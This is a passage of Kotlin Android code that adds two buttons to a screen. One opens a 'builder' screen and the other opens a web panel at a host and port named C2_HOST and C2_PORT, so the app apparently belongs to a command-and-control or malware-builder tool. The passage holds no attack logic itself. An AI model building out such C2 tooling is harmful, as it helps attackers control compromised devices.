                ViewGroup.LayoutParams.MATCH_PARENT, dp(42)
            ).also { it.topMargin = dp(8) }
        }
        card.addView(btnBuilder)
        card.addView(btnPanel)
        scroll.addView(card)
        root.addView(scroll)
        setContentView(root)

        btnBuilder.setOnClickListener { showBuilderScreen() }
        btnPanel.setOnClickListener {
            startActivity(
                Intent(Intent.ACTION_VIEW, Uri.parse("http://$C2_HOST:$C2_PORT"))
            )
        }
    }
}